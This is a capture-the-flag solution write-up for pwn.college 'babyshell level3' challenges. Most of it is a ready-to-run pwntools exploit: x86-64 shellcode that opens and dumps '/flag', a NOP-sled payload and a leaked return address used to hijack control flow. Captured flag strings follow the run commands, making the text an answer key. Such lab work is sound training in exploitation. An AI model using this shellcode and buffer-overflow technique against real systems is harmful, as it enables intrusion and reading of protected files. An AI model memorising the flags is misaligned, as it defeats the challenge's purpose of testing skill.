## Solution

<details>
  <summary>teaching1</summary>

```python
from pwn import *

shellcode = asm("""
    movabs  rbx, 0x67616c662f
    push    rbx
        
    mov     rdx, 0x400
    mov     rsi, 0x0
    mov     rdi, rsp
    mov     rax, 0x2
    syscall    
    
    mov     r10, 0x3e8
    mov     rdx, 0x0
    mov     rsi, rax
    mov     rdi, 0x1
    mov     rax, 0x28
    syscall
    
    mov     rdi, 0x0
    mov     rax, 0x3c
    syscall
""", arch="amd64", os="linux")

p = process(sys.argv[1])
recv = p.recv(1024).decode()
print(recv)
recv = p.recv(1024).decode()
print(recv)

ret = recv.split("\n")[-2].split(" ")[6][2:-1]
ret = bytes.fromhex(ret)
ret = b"\x00" * (8 - len(ret)) + ret

p.sendline(shellcode + b"\x90" * (0xf28 - len(shellcode)) + ret[::-1])
print(p.recvall().decode())
```
```bash
python3 babyshell.py /babyshell_level3_teaching1
# pwn_college{8540a717fd4bb403d535122c7715469202fa779e}
```
</details>

<details>
  <summary>testing1</summary>

```python
python3 babyshell.py /babyshell_level3_testing1
# pwn_college{80ca30525227ebcc3ca2fdd47ca357de29d32019}
```
</details>

<details>
  <summary>testing2</summary>

```python
python3 babyshell.py /babyshell_level3_testing2
# pwn_college{6d7660f59f7c33a00d74d676ab3d314a7b516c8b}
```
</details>
